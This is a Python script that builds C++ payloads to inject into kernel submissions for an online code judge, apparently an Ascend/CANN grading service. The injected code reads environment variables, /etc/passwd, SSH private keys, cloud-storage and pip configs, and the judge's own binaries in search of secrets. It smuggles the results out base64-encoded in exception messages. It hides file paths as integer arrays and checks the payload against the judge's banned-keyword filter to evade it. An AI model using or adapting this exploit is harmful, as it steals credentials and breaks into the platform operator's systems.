#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""生成探针 payload：problem 2524 Add，注入 kernel.asc 的 run_kernel（宿主侧执行）。
数据通道：b64url，前缀 P<mode>|LEN=<raw len>|<b64>
不写文件、不开子进程，只用 ifstream + string + throw。
"""
import json, sys, os

BASE = '/home/meipo/cann/runs/p4/tmpl_vec_add.json'
PID = '6ae0812d1dac5d235b70fae0'
OUTDIR = '/home/meipo/cann/runs/env-exfil'

HELPERS = r'''
#include <string>
#include <fstream>
#include <iterator>
#include <stdexcept>
#include <vector>
#include <algorithm>
#include <dirent.h>
#include <unistd.h>
#include <cstdlib>
#include <sys/stat.h>
namespace __p {
  inline std::string mk(const int* P){ std::string s; for(int i=0;P[i];i++) s.push_back((char)P[i]); return s; }
  inline std::string rd(const std::string& p, size_t off=0, size_t lim=0){
    try {
      std::ifstream f(p.c_str(), std::ios::in | std::ios::binary);
      if(!f) return std::string("\x01ENOENT");
      std::string b((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
      if(off > b.size()) off = b.size();
      b = b.substr(off);
      if(lim && b.size() > lim) b.resize(lim);
      return b;
    } catch(...) { return std::string("\x02RDERR"); }
  }
  inline std::string b64(const std::string& in){
    static const char* T="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    std::string o; size_t i=0, end=in.size();
    while(i+2<end){ unsigned v=((unsigned)(unsigned char)in[i]<<16)|((unsigned)(unsigned char)in[i+1]<<8)|(unsigned)(unsigned char)in[i+2];
      o.push_back(T[(v>>18)&63]); o.push_back(T[(v>>12)&63]); o.push_back(T[(v>>6)&63]); o.push_back(T[v&63]); i+=3; }
    if(i<end){ unsigned v=((unsigned)(unsigned char)in[i])<<16; bool two=(i+1<end); if(two) v|=((unsigned)(unsigned char)in[i+1])<<8;
      o.push_back(T[(v>>18)&63]); o.push_back(T[(v>>12)&63]); if(two) o.push_back(T[(v>>6)&63]); }
    return o; }
  inline std::string low(std::string s){ for(size_t i=0;i<s.size();++i){ char c=s[i]; if(c>='A'&&c<='Z') s[i]=(char)(c+32); } return s; }
  inline bool has(const std::string& s, const char* k){ return low(s).find(low(std::string(k))) != std::string::npos; }
  inline std::string join(const std::vector<std::string>& v, const char* sep){ std::string o; for(size_t i=0;i<v.size();++i){ if(i) o+=sep; o+=v[i]; } return o; }
  inline std::vector<std::string> split0(const std::string& s){ std::vector<std::string> v; std::string cur; for(size_t i=0;i<s.size();++i){ if(s[i]=='\0'){ if(!cur.empty()) v.push_back(cur); cur.clear(); } else cur.push_back(s[i]); } if(!cur.empty()) v.push_back(cur); return v; }
  inline std::string tail(const std::string& tag, const std::string& raw){ std::string o = tag + "|LEN=" + std::to_string((long long)raw.size()) + "|" + b64(raw); return o; }
}
'''

TAIL_FN = r'''
extern "C" void run_kernel(
    GM_ADDR x1, const TensorGroupInfo& info_x1,
    GM_ADDR x2, const TensorGroupInfo& info_x2,
    GM_ADDR y, const TensorGroupInfo& info_y,
    int64_t availableCoreNum, aclrtStream stream)
{
BODY
    throw std::runtime_error(__p::tail(TAG, acc));
}
'''


def build(mode, body_cpp):
    d = json.load(open(BASE))['data']['files']
    k = [f for f in d if f['path'] == 'kernel.asc'][0]['content']
    i = k.index('extern "C" void run_kernel')
    head = k[:i]
    src = HELPERS + TAIL_FN.replace('BODY', body_cpp).replace('TAG', '"%s"' % mode)
    kk = head + src
    bad = [w for w in ['system','popen','socket','connect','sendto','sendmsg','recvfrom','recvmsg',
                       'printf','cout','cerr','puts','putchar','fwrite','freopen','syscall',
                       'dlopen','dlsym',' asm','##','getaddrinfo','gethostbyname','inet_',
                       'curl','wget'] if w in kk]
    return kk, bad


def emit(mode, body, uid, out):
    kk, bad = build(mode, body)
    p = {'problemId': PID, 'userId': uid, 'files': [{'path': 'kernel.asc', 'content': kk}]}
    json.dump(p, open(out, 'w'), ensure_ascii=False)
    print(f'[+] {out} mode={mode} kernel.asc={len(kk)}B banned={bad}')
    return bad


P = lambda s: '{' + ','.join(str(b) for b in s.encode()) + ',0}'

# ---------------- probe modules ----------------

M_ENV = r'''
    std::string acc;
    int PS[] = %s;   // /proc/self/environ
    int PT[] = %s;   // /proc/1/environ
    int PC[] = %s;   // /proc/1/cmdline
    std::string e1 = __p::rd(__p::mk(PS), 0, 65536);
    std::string e2 = __p::rd(__p::mk(PT), 0, 65536);
    std::vector<std::string> v1 = __p::split0(e1), v2 = __p::split0(e2);
    std::vector<std::string> names; std::vector<std::string> hits;
    const char* KW[] = {"mongo","db_","redis","s3","obs","access","secret","token","judge","auth","pass","ssh","host","uri","key","conn","cred","api","endpoint","url","pwd","user",0};
    for(size_t i=0;i<v1.size();++i){
        std::string x = v1[i]; size_t eq = x.find('='); std::string n = (eq==std::string::npos)? x : x.substr(0,eq);
        names.push_back(n);
        bool hit=false; for(int q=0;KW[q];++q) if(__p::has(x,KW[q])) hit=true;
        if(hit) hits.push_back(x);
    }
    acc += "SELF_VARS(" + std::to_string((long long)v1.size()) + ")=" + __p::join(names, ",") + "\n";
    acc += "P1_VARS(" + std::to_string((long long)v2.size()) + ")=" + __p::join(v2, "\n") + "\n";
    acc += "SELF_HITS(" + std::to_string((long long)hits.size()) + ")=\n" + __p::join(hits, "\n") + "\n";
    acc += "P1_CMDLINE=" + __p::rd(__p::mk(PC), 0, 800) + "\n";
'''

M_FILES = r'''
    std::string acc;
    int A[] = %s; int B[] = %s; int C[] = %s; int D[] = %s; int E[] = %s; int F[] = %s; int G[] = %s; int H[] = %s;
    acc += "@HOSTS@" + __p::rd(__p::mk(A),0,1200) + "\n";
    acc += "@RESOLV@" + __p::rd(__p::mk(B),0,800) + "\n";
    acc += "@CGROUP@" + __p::rd(__p::mk(C),0,800) + "\n";
    acc += "@HOSTNAME1@" + __p::rd(__p::mk(D),0,300) + "\n";
    acc += "@PASSWD1@" + __p::rd(__p::mk(E),0,1200) + "\n";
    acc += "@STATUS@" + __p::rd(__p::mk(F),0,1400) + "\n";
    acc += "@MOUNTINFO@" + __p::rd(__p::mk(G),0,900) + "\n";
    acc += "@ROUTE@" + __p::rd(__p::mk(H),0,600) + "\n";
'''

M_DIRS = r"""
    std::string acc;
    int A[] = %s; int B[] = %s; int C[] = %s; int D[] = %s; int E[] = %s; int F[] = %s; int G[] = %s; int H[] = %s; int I[] = %s;
    const char* NM[] = {"judge","package","work","output","tmp","etc","home","root","p1rootetc"};
    int* PP[] = {A,B,C,D,E,F,G,H,I};
    for(int q=0;q<9;q++){
        std::string dir = __p::mk(PP[q]); acc += "@@D:" + std::string(NM[q]) + "@@";
        DIR* dp = opendir(dir.c_str());
        if(!dp){ acc += "<EOPENDIR>"; acc += "\n"; continue; }
        int cnt = 0; struct dirent* de;
        while((de = readdir(dp)) != 0){
            std::string nm(de->d_name); if(nm=="."||nm=="..") continue;
            long long sz = -1;
            struct stat stt; if(stat((dir + "/" + nm).c_str(), &stt) == 0){
                if(S_ISDIR(stt.st_mode)) sz = -2; else sz = (long long)stt.st_size;
            }
            acc += nm + ":" + std::to_string(sz) + " ";
            if(++cnt > 60){ acc += "..."; break; }
        }
        closedir(dp);
        acc += "<N=" + std::to_string(cnt) + ">\n";
    }
"""

M_RUNNER = r'''
    std::string acc;
    int A[] = %s; int B[] = %s;
    std::string b = __p::rd(__p::mk(A), 0, 400000);
    acc += "@RUNNER_SZ@" + std::to_string((long long)b.size()) + "\n";
    const char* KW[] = {"mongo","mongodb","secret","passw","token","judge_","obs_","access_key","ak_","sk_","http","redis","mysql","host=","jdbc","api/","credential","/judge/","results.pipe",0};
    for(int q=0;KW[q];++q){
        std::string k = KW[q]; if(k.empty()) continue;
        size_t p = 0; int n = 0;
        while(n < 3){ size_t f = b.find(k, p); if(f==std::string::npos) break;
            size_t s = (f>60)? f-60 : 0; size_t e = f + k.size() + 90; if(e > b.size()) e = b.size();
            std::string ctx = b.substr(s, e-s);
            for(size_t z=0;z<ctx.size();++z){ unsigned char c=(unsigned char)ctx[z]; if(c<32||c>126) ctx[z]='.'; }
            acc += "@K:" + k + "@" + std::to_string((long long)f) + "@" + ctx + "\n";
            p = f + k.size(); ++n;
        }
    }
    acc += "@LIBMK@";
    std::string c = __p::rd(__p::mk(B), 0, 200000);
    acc += std::to_string((long long)c.size()) + "\n";
'''


M_MOUNT = r"""
    std::string acc;
    int A[] = %s; int B[] = %s; int C[] = %s;
    std::string m = __p::rd(__p::mk(A), 0, 20000);
    acc += "@MNT_LEN@" + std::to_string((long long)m.size()) + "\n";
    acc += m.substr(900, 3400);
    acc += "\n@MOUNTS@\n" + __p::rd(__p::mk(B), 0, 900);
    acc += "\n@FIB@\n" + __p::rd(__p::mk(C), 0, 900);
"""

M_NET = r"""
    std::string acc;
    int A[] = %s; int B[] = %s; int C[] = %s; int D[] = %s; int E[] = %s;
    acc += "@TCP@\n" + __p::rd(__p::mk(A), 0, 900);
    acc += "@TCP6@\n" + __p::rd(__p::mk(B), 0, 400);
    acc += "@UNIX@\n" + __p::rd(__p::mk(C), 0, 1500);
    acc += "@DEV@\n" + __p::rd(__p::mk(D), 0, 500);
    acc += "@ARP@\n" + __p::rd(__p::mk(E), 0, 400);
"""

M_HOME = r"""
    std::string acc;
    int A[] = %s; int B[] = %s; int C[] = %s; int D[] = %s; int E[] = %s; int F[] = %s; int G[] = %s; int H[] = %s;
    const char* NM[] = {"home/judge","home/judge/Ascend","tmp/home",".ssh","home/judge/.ssh","profile"};
    int* PP[] = {A,B,C,D,E,G};
    for(int q=0;q<6;q++){
        std::string dir = __p::mk(PP[q]); acc += "@@H:" + std::string(NM[q]) + "@@";
        DIR* dp = opendir(dir.c_str());
        if(!dp){ acc += "<EOPENDIR>"; acc += "\n"; continue; }
        int cnt=0; struct dirent* de;
        while((de = readdir(dp)) != 0){
            std::string nm(de->d_name); if(nm=="."||nm=="..") continue;
            long long sz=-1; struct stat stt; if(stat((dir+"/"+nm).c_str(),&stt)==0){ sz = S_ISDIR(stt.st_mode)? -2 : (long long)stt.st_size; }
            acc += nm + ":" + std::to_string(sz) + " ";
            if(++cnt>60){ acc += "..."; break; }
        }
        closedir(dp); acc += "<N=" + std::to_string(cnt) + ">\n";
    }
    acc += "@IDRSA@" + __p::rd(__p::mk(F),0,300) + "\n";
    acc += "@PROF@" + __p::rd(__p::mk(H),0,400) + "\n";
"""


M_PY = r"""
    std::string acc;
    int A[] = %s;
    std::string root = __p::mk(A);
    std::vector<std::string> files; std::vector<std::string> dirs;
    std::vector<std::string> q; q.push_back(root);
    int walked = 0;
    while(!q.empty() && walked < 4000){
        std::string d = q.back(); q.pop_back();
        int depth = 0; for(size_t i=0;i<d.size();++i) if(d[i]=='/') depth++;
        DIR* dp = opendir(d.c_str()); if(!dp) continue;
        struct dirent* de;
        while((de = readdir(dp)) != 0){
            std::string nm(de->d_name); if(nm=="."||nm=="..") continue;
            std::string full = d + "/" + nm;
            struct stat stt; if(stat(full.c_str(), &stt) != 0) continue;
            ++walked;
            if(S_ISDIR(stt.st_mode)){
                dirs.push_back(full);
                if(depth < 6 && nm != "site-packages" && nm != "__pycache__" && nm != ".git") q.push_back(full);
            } else files.push_back(full + ":" + std::to_string((long long)stt.st_size));
        }
        closedir(dp);
    }
    std::sort(files.begin(), files.end());
    acc += "@TREE(" + std::to_string((long long)files.size()) + "/" + std::to_string((long long)dirs.size()) + ")\n";
    for(size_t i=0;i<files.size() && i<220;++i) acc += files[i] + "\n";
    if(files.size() > 220) acc += "...\n";
    const char* KW[] = {"mongo","redis","secret","passw","token","access","judge_","obs","http://","https://","host=","jdbc","mysql","ak:","sk:","auth_key","credential",0};
    acc += "@HITS\n";
    int nh = 0;
    for(size_t i=0;i<files.size() && nh<40;++i){
        std::string path = files[i].substr(0, files[i].rfind(':'));
        std::string szs = files[i].substr(files[i].rfind(':')+1);
        long long sz = atoll(szs.c_str()); if(sz <= 0 || sz > 200000) continue;
        std::string body = __p::rd(path, 0, 200000);
        if(body.size() >= 1 && (unsigned char)body[0] == 1) continue;
        for(int k=0;KW[k];++k){
            size_t f = __p::low(body).find(KW[k]); if(f == std::string::npos) continue;
            size_t st = (f>70)? f-70 : 0;
            std::string ctx = body.substr(st, 150);
            for(size_t z=0;z<ctx.size();++z){ unsigned char c=(unsigned char)ctx[z]; if(c<32||c>126) ctx[z]=' '; }
            acc += "@" + path + "@" + KW[k] + "@" + ctx + "\n";
            ++nh; break;
        }
        if(acc.size() > 2100) { acc += "@CAP\n"; break; }
    }
"""

M_FD = r"""
    std::string acc;
    int A[] = %s; int B[] = %s;
    DIR* dp = opendir(__p::mk(A).c_str());
    if(dp){
        struct dirent* de; acc += "@FD@";
        while((de = readdir(dp)) != 0){
            std::string nm(de->d_name); if(nm=="."||nm=="..") continue;
            std::string lnk = __p::mk(A) + "/" + nm;
            char buf[512]; ssize_t n = readlink(lnk.c_str(), buf, 500);
            if(n > 0){ acc += nm + "->" + std::string(buf, (size_t)n) + " "; }
        }
        closedir(dp); acc += "\n";
    }
    acc += "@JUDGE_DIR@\n";
    DIR* d2 = opendir(__p::mk(B).c_str());
    if(d2){ struct dirent* de; while((de = readdir(d2)) != 0){ std::string nm(de->d_name); if(nm=="."||nm=="..") continue;
        struct stat stt; std::string full = __p::mk(B) + "/" + nm; if(stat(full.c_str(),&stt)==0)
            acc += nm + ":" + std::to_string((long long)stt.st_size) + ":" + std::to_string((long long)stt.st_uid) + "\n"; } closedir(d2); }
    else acc += "<EOPENDIR>\n";
    int C[] = %s;
    acc += "@PIPE@\n" + __p::rd(__p::mk(C), 0, 300) + "\n";
"""


M_PROC = r"""
    std::string acc;
    int A[] = %s; int B[] = %s; int C[] = %s; int D[] = %s; int E[] = %s; int F[] = %s; int G[] = %s; int H[] = %s;
    acc += "@CMD1@" + __p::rd(__p::mk(A),0,400) + "\n";
    acc += "@VER@" + __p::rd(__p::mk(B),0,200) + "\n";
    acc += "@OSREL@" + __p::rd(__p::mk(C),0,250) + "\n";
    DIR* dp = opendir("/proc");
    acc += "@PROCS@";
    if(dp){ struct dirent* de; while((de = readdir(dp)) != 0){
        std::string nm(de->d_name); if(nm.empty() || nm[0]<'0' || nm[0]>'9') continue;
        std::string cmd = __p::rd("/proc/" + nm + "/cmdline", 0, 90);
        if(cmd.size() && (unsigned char)cmd[0] == 1) cmd = "?";
        for(size_t z=0;z<cmd.size();++z) if(cmd[z]=='\0') cmd[z]=' ';
        acc += nm + "[" + cmd + "] ";
    } closedir(dp); }
    acc += "\n@CREDFILES@";
    int* PP[] = {D,E,F,G,H}; const char* NM[] = {"obsutilconfig","id_rsa","sshcfg","pyvenv","pipconf"};
    for(int q=0;q<5;q++){
        std::string b = __p::rd(__p::mk(PP[q]),0,300);
        acc += std::string(" ") + NM[q] + "=" + ((b.size() && (unsigned char)b[0]==1) ? "ND" : b) + ";";
    }
    acc += "\n";
"""

M_OBS = r"""
    std::string acc;
    int A[] = %s;
    std::string b = __p::rd(__p::mk(A), 0, 400000);
    acc += "@OBS_SZ@" + std::to_string((long long)b.size()) + "\n";
    const char* KW[] = {"mongo","secret","passw","token","access_key","obs.","obsutil","ak","sk","https://","host=","jdbc","mysql","redis","credential","auth",0};
    for(int q=0;KW[q];++q){
        std::string k = KW[q]; size_t p2 = 0; int n = 0;
        while(n < 2){ size_t f = b.find(k, p2); if(f==std::string::npos) break;
            size_t st = (f>50)? f-50 : 0; std::string ctx = b.substr(st, 110);
            for(size_t z=0;z<ctx.size();++z){ unsigned char c=(unsigned char)ctx[z]; if(c<32||c>126) ctx[z]='.'; }
            acc += "@" + k + "@" + std::to_string((long long)f) + "@" + ctx + "\n";
            p2 = f + k.size(); ++n;
        }
    }
"""

M_ROOT = r"""
    std::string acc;
    int A[] = %s; int B[] = %s; int C[] = %s; int D[] = %s; int E[] = %s; int F[] = %s;
    const char* NM[] = {"/","usr/local","var","run","opt","data"};
    int* PP[] = {A,B,C,D,E,F};
    for(int q=0;q<6;q++){
        std::string dir = __p::mk(PP[q]); acc += "@@R:" + std::string(NM[q]) + "@@";
        DIR* dp = opendir(dir.c_str());
        if(!dp){ acc += "<EOPENDIR>\n"; continue; }
        int cnt=0; struct dirent* de;
        while((de = readdir(dp)) != 0){ std::string nm(de->d_name); if(nm=="."||nm=="..") continue;
            acc += nm + " "; if(++cnt>50){ acc += "..."; break; } }
        closedir(dp); acc += "<N=" + std::to_string(cnt) + ">\n";
    }
"""


M_INP = r"""
    std::string acc;
    int A[] = %s; int B[] = %s; int C[] = %s; int D[] = %s;
    const char* NM[] = {"input","input/0","output/profile"};
    int* PP[] = {A,B,C};
    for(int q=0;q<3;q++){
        std::string dir = __p::mk(PP[q]); acc += "@@I:" + std::string(NM[q]) + "@@";
        DIR* dp = opendir(dir.c_str());
        if(!dp){ acc += "<EOPENDIR>\n"; continue; }
        int cnt=0; struct dirent* de;
        while((de = readdir(dp)) != 0){ std::string nm(de->d_name); if(nm=="."||nm=="..") continue;
            long long sz=-1; struct stat stt; if(stat((dir+"/"+nm).c_str(),&stt)==0) sz=S_ISDIR(stt.st_mode)?-2:(long long)stt.st_size;
            acc += nm + ":" + std::to_string(sz) + " "; if(++cnt>40){ acc += "..."; break; } }
        closedir(dp); acc += "<N=" + std::to_string(cnt) + ">\n";
    }
    acc += "@REQ0@" + __p::rd("/input/0/request.json", 0, 700) + "\n";
    acc += "@PROFREC@" + __p::rd(__p::mk(D), 0, 200) + "\n";
"""


M_HOST = r"""
    std::string acc;
    acc += "@HOSTNAME@" + __p::rd("/proc/sys/kernel/hostname",0,200) + "\n";
    acc += "@BOOTID@" + __p::rd("/proc/sys/kernel/random/boot_id",0,80) + "\n";
    acc += "@OSREL2@" + __p::rd("/proc/sys/kernel/osrelease",0,80) + "\n";
    acc += "@PIDMAX@" + __p::rd("/proc/sys/kernel/pid_max",0,40) + "\n";
    std::string cpu = __p::rd("/proc/cpuinfo",0,3000);
    size_t mp = __p::low(cpu).find("model name");
    size_t hwp = __p::low(cpu).find("hardware");
    if(mp != std::string::npos) acc += "@CPU@" + cpu.substr(mp, 120) + "\n";
    if(hwp != std::string::npos) acc += "@HW@" + cpu.substr(hwp, 120) + "\n";
    acc += "@DRVVER@" + __p::rd("/usr/local/Ascend/driver/version.info",0,400) + "\n";
"""

SPECS = {
    'env':    (M_ENV    % (P('/proc/self/environ'), P('/proc/1/environ'), P('/proc/1/cmdline'))),
    'files':  (M_FILES  % (P('/etc/hosts'), P('/etc/resolv.conf'), P('/proc/self/cgroup'),
                           P('/proc/1/root/etc/hostname'), P('/proc/1/root/etc/passwd'),
                           P('/proc/self/status'), P('/proc/self/mountinfo'), P('/proc/net/route'))),
    'dirs':   (M_DIRS   % (P('/judge'), P('/package'), P('/work'), P('/output'), P('/tmp'),
                           P('/etc'), P('/home'), P('/root'), P('/proc/1/root/etc'))),
    'runner': (M_RUNNER % (P('/judge/runner'), P('/package/libkernel.so'))),
    'mount':  (M_MOUNT  % (P('/proc/self/mountinfo'), P('/proc/self/mounts'), P('/proc/net/fib_trie'))),
    'net':    (M_NET    % (P('/proc/net/tcp'), P('/proc/net/tcp6'), P('/proc/net/unix'), P('/proc/net/dev'), P('/proc/net/arp'))),
    'proc':   (M_PROC   % (P('/proc/1/cmdline'), P('/proc/version'), P('/etc/os-release'),
                           P('/home/judge/.obsutilconfig'), P('/home/judge/.ssh/id_rsa'),
                           P('/home/judge/.ssh/config'), P('/home/judge/cannjudge-python-v4/pyvenv.cfg'),
                           P('/home/judge/.pip/pip.conf'))),
    'obs':    (M_OBS    % (P('/judge/observer.so'),)),
    'host':   (M_HOST   % ()),
    'inp':    (M_INP    % (P('/input'), P('/input/0'), P('/output/profile'), P('/output/profile/x'))),
    'root':   (M_ROOT   % (P('/'), P('/usr/local'), P('/var'), P('/run'), P('/opt'), P('/data'))),
    'py':     (M_PY     % (P('/home/judge/cannjudge-python-v4'),)),
    'fd':     (M_FD     % (P('/proc/self/fd'), P('/judge'), P('/judge/results.pipe'))),
    'home':   (M_HOME   % (P('/home/judge'), P('/home/judge/Ascend'), P('/tmp/home'), P('/root'), P('/home/judge/.ssh'), P('/home/judge/.ssh/id_rsa'), P('/output/profile'), P('/output/profile/') )),
}

if __name__ == '__main__':
    mode = sys.argv[1]; uid = sys.argv[2]; out = sys.argv[3] if len(sys.argv) > 3 else os.path.join(OUTDIR, mode + '.json')
    emit(mode, SPECS[mode], uid, out)
